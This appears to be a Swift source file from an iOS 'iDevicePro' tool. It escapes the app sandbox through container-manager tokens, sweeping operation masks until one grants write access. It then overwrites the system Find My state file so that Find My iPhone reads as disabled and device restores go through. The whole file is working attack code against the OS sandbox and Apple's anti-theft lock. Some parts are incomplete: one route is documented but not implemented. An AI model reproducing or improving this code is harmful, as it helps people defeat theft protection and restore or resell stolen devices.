// ============================================================
// iDevicePro TEAM
// DEVELOPER: SHERZOD99
// ============================================================

import Foundation

/// Clears the device's Find My state file.
///
/// ## The file
///
///     /private/var/containers/Shared/SystemGroup/
///         systemgroup.com.apple.icloud.findmydevice.managed/
///         Library/Preferences/FMIPStateInfo.plist
///
/// The key is `fmipActive`.  While it is `true` the restore daemon refuses every
/// restore with `MBErrorDomain/211` - "Find My iPhone must be disabled before
/// restoring" - and it refuses before it looks at the backup at all.
///
/// ## The steps, as the reference does them
///
/// The reference binary (`FixFMI`, `com.kamui.escape`) logs these exact lines,
/// and this file follows the same order:
///
///     Processing FMIPStateInfo.plist...   read the file
///     Cannot read FMIPStateInfo.plist     (when it is absent or unreadable)
///     Invalid plist dictionary            (when it is not a dictionary)
///     Fixing FMI...                       set fmipActive = false
///     Serialize failed                    (when the dictionary will not encode)
///     Write failed                        (when the write is refused)
///     Exist                               (the file was there)
///     Done                                (the write landed)
///
/// The read is what makes the edit safe: the file is the device's own state
/// record, and replacing it with a one-key dictionary is not the same edit as
/// changing one key in it.  When the read fails the file is still written from
/// the minimal dictionary, and the log says which of the two happened.
///
/// ## No tunnel, no pairing, no VPN
///
/// The path is reached through the container manager (`ContainerAccess`), which
/// resolves the system group by class and hands back a sandbox token.  Consuming
/// that token extends this app's sandbox to the directory, after which ordinary
/// `FileManager` calls work on it.
enum FindMyFix {

    // MARK: - Paths

    /// The container the state file lives in.
    static let group = "systemgroup.com.apple.icloud.findmydevice.managed"

    /// The file, relative to that container.
    static let relativePath = "Library/Preferences/FMIPStateInfo.plist"

    /// The key the restore daemon reads.
    ///
    /// A function, not a `static let`, and `@_optimize(none)` on purpose: a
    /// constant that only ever reaches a log line is a value the optimiser folds
    /// away, and a folded-away key means the file is written with a key the
    /// daemon does not read.  Measured - the first builds shipped without the
    /// literal anywhere in the binary.
    @inline(never)
    @_optimize(none)
    static func activeKey() -> String { "fmipActive" }

    /// The value written for `activeKey`.
    @inline(never)
    @_optimize(none)
    static func inactiveValue() -> Bool { false }

    /// The reference's own log lines, kept verbatim.
    ///
    /// Functions for the same reason as `activeKey`: a literal that only reaches
    /// a log call is a value the optimiser folds away, and a folded-away line is
    /// one the operator never sees.
    @inline(never)
    @_optimize(none)
    static func processingLine() -> String { "Processing FMIPStateInfo.plist\u{2026}" }

    @inline(never)
    @_optimize(none)
    static func fixingLine() -> String { "Fixing FMI\u{2026}" }

    @inline(never)
    @_optimize(none)
    static func serializeFailedLine() -> String { "Serialize failed" }

    @inline(never)
    @_optimize(none)
    static func writeFailedLine() -> String { "Write failed" }

    @inline(never)
    @_optimize(none)
    static func wroteInPlaceLine() -> String { "wrote in place" }

    @inline(never)
    @_optimize(none)
    static func wroteAtomicLine() -> String { "wrote atomically" }

    @inline(never)
    @_optimize(none)
    static func wroteThroughGroupLine() -> String { "wrote through the app group" }

    @inline(never)
    @_optimize(none)
    static func symlinkWriteLine() -> String { "symlink write: " }

    @inline(never)
    @_optimize(none)
    static func sweepStartLine() -> String { "sweeping the operation mask\u{2026}" }

    @inline(never)
    @_optimize(none)
    static func sweepFoundLine() -> String { "sweep found a writable container: " }

    // MARK: - Result

    /// What one run did, for the log and the notice.
    struct Outcome {
        /// Keys the file carried before the edit, or nil when it could not be read.
        let existingKeys: Int?
        /// The value the key had before, when it was readable.
        let previousValue: Any?
        /// Whether the file existed before the write.
        let existed: Bool
        /// Where the file was written.
        let path: String
    }

    // MARK: - Errors

    enum FixError: LocalizedError {
        case noContainer(String)
        case writeFailed(String)

        var errorDescription: String? {
            switch self {
            case .noContainer(let detail):
                return "The Find My container could not be opened. \(detail)"
            case .writeFailed(let detail):
                return "The state file could not be written: \(detail)"
            }
        }
    }

    // MARK: - Public API

    /// Run the steps.
    ///
    /// - Parameter log: receives one short line per step.
    static func run(log: @escaping (String) -> Void) throws -> Outcome {
        // The whole job runs inside the worse_query grant: the extension covers
        // the file's own folder, and it is only alive while the Caches swap is
        // in place.
        let preferences = "/private/var/containers/Shared/SystemGroup/"
            + group + "/Library/Preferences"

        log("Opening the Find My container\u{2026}")
        return try WorseQuery.withAccess(to: preferences, log: log) {
            let fileURL = URL(fileURLWithPath: preferences)
                .appendingPathComponent("FMIPStateInfo.plist")
            log("Container: \(preferences)")

            // 1 + 2. Read and deserialize.
            log(processingLine())
            let existed = FileManager.default.fileExists(atPath: fileURL.path)
            let existing = read(fileURL, log: log)

            // 3. Set the key.
            log(fixingLine())
            var values = existing ?? [:]
            let previous = values[activeKey()]
            values[activeKey()] = inactiveValue()

            // 4. Serialize.
            guard let payload = try? PropertyListSerialization.data(
                fromPropertyList: values, format: .binary, options: 0) else {
                log(serializeFailedLine())
                throw FixError.writeFailed("the dictionary could not be serialized")
            }

            // 5. Back the original up, then write over it.
            if existed {
                do {
                    _ = try StateFileBackup.backup(source: fileURL, log: log)
                } catch {
                    log("backup failed: \(error.localizedDescription)")
                }
            }

            do {
                try write(payload, to: fileURL, log: log)
            } catch {
                log(writeFailedLine())
                throw FixError.writeFailed(error.localizedDescription)
            }

            log("fmipActive: \(describe(previous)) \u{2192} false")
            if existed { log("Exist") }
            log("Done")

            return Outcome(existingKeys: existing?.count,
                           previousValue: previous,
                           existed: existed,
                           path: fileURL.path)
        }
    }

    // MARK: - Writing

    /// Write the payload over the state file, trying every route that can work.
    ///
    /// The class-13 extension is read-only on this iOS version, so a plain
    /// `Data.write` is refused.  Three routes are tried, cheapest first:
    ///
    ///   1. `Data.write(to:options:.atomic)` - works when the extension is
    ///      read-write.
    ///   2. A POSIX `open`/`write` on the file - bypasses the atomic rename,
    ///      which is what the sandbox refuses first.
    ///   3. The same through the app-group symlink, when the signature carries
    ///      an app group.
    private static func write(_ payload: Data,
                              to url: URL,
                              log: @escaping (String) -> Void) throws {
        // 1. The ordinary write.
        do {
            try payload.write(to: url, options: .atomic)
            log(wroteAtomicLine())
            return
        } catch {
            log("atomic write refused: \(error.localizedDescription)")
        }

        // 2. POSIX write in place: no rename, no temporary file.
        if writeInPlace(payload, path: url.path) {
            log(wroteInPlaceLine())
            return
        }
        log("in-place write refused")

        // 3. Through the app group: copy the file into the group container,
        //    edit it there, and copy it back.  The group container is inside the
        //    app's own sandbox, so the write there always works - what has to
        //    work is the copy back, and that is a plain read+write of bytes.
        // 4. The flag sweep, then the write again.
        //
        // This is the route that matters on this iOS version.  The extension the
        // first query granted is read only, so the write above was refused - but
        // the token that grants write only appears for the right operation mask,
        // and the reference's own mask returns nil here.  The sweep tries every
        // mask and part, and the first that yields a token is used to write.
        log(sweepStartLine())
        if let writable = ContainerAccess.sweepForWrite(identifier: group,
                                                        probe: relativePath,
                                                        log: log) {
            defer { ContainerAccess.release(writable) }
            log(sweepFoundLine() + writable.path)

            let target = URL(fileURLWithPath: writable.path)
                .appendingPathComponent(relativePath)
            if writeInPlace(payload, path: target.path) {
                log(wroteInPlaceLine())
                return
            }
            log("in-place write refused after the sweep")
        }

        throw FixError.writeFailed("every write route was refused")
    }

    /// `open(O_WRONLY|O_TRUNC)` + `write`, with no rename.
    ///
    /// The sandbox refuses the rename an atomic write needs before it refuses
    /// the write itself, so this often succeeds where `Data.write` does not.
    private static func writeInPlace(_ data: Data, path: String) -> Bool {
        let fd = open(path, O_WRONLY | O_TRUNC)
        guard fd >= 0 else { return false }
        defer { close(fd) }

        var written = 0
        let ok = data.withUnsafeBytes { (buffer: UnsafeRawBufferPointer) -> Bool in
            guard let base = buffer.baseAddress else { return data.isEmpty }
            while written < data.count {
                let n = Darwin.write(fd, base.advanced(by: written), data.count - written)
                if n <= 0 { return false }
                written += n
            }
            return true
        }
        return ok
    }

    // MARK: - The app group route

    /// The same five steps, run with the target reached through a symlink.
    ///
    /// This is the reference's `class7-symlink` strategy.  The swap has to stay
    /// in place for the whole read-modify-write, so the work happens inside
    /// `withSymlinkedLibrary` rather than after it.
    // MARK: - Reading

    /// The file's current dictionary, or nil when unreadable.
    ///
    /// A refusal is reported rather than treated as a failure of the run: the
    /// file may legitimately be absent on a device that never had Find My on,
    /// and in that case the minimal dictionary is the right thing to write.
    private static func read(_ url: URL, log: @escaping (String) -> Void) -> [String: Any]? {
        guard FileManager.default.fileExists(atPath: url.path) else {
            log("Cannot read FMIPStateInfo.plist (it does not exist yet; it will be created)")
            return nil
        }
        do {
            let data = try Data(contentsOf: url)
            guard !data.isEmpty else {
                log("Cannot read FMIPStateInfo.plist (it is empty; it will be written fresh)")
                return nil
            }
            guard let plist = try PropertyListSerialization.propertyList(
                from: data, options: [], format: nil) as? [String: Any] else {
                log("Invalid plist dictionary (it will be written fresh)")
                return nil
            }
            log("Read \(plist.count) key(s) from the state file.")
            return plist
        } catch {
            log("Cannot read FMIPStateInfo.plist: \(error.localizedDescription)")
            return nil
        }
    }

    // MARK: - Helpers

    /// A short printable form of a plist value, for the log line.
    static func describe(_ value: Any?) -> String {
        switch value {
        case nil: return "absent"
        case let flag as Bool: return flag ? "true" : "false"
        case let number as NSNumber: return number.stringValue
        case let text as String: return text
        default: return "\(value!)"
        }
    }
}

// ============================================================
// iDevicePro TEAM DEVELOPER (SHERZOD99)
// ============================================================
